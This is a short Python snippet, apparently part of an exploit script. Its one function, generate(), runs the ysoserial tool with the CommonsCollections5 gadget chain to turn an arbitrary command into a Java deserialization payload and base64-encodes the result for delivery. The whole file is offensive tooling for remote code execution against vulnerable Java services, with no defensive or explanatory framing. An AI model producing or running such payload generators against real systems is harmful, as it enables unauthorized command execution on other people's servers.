import base64
import subprocess

def generate(command):
    gadget = "CommonsCollections5"
    payload = subprocess.check_output(["ysoserial", gadget, command])
    payload = base64.b64encode(payload)
    return payload
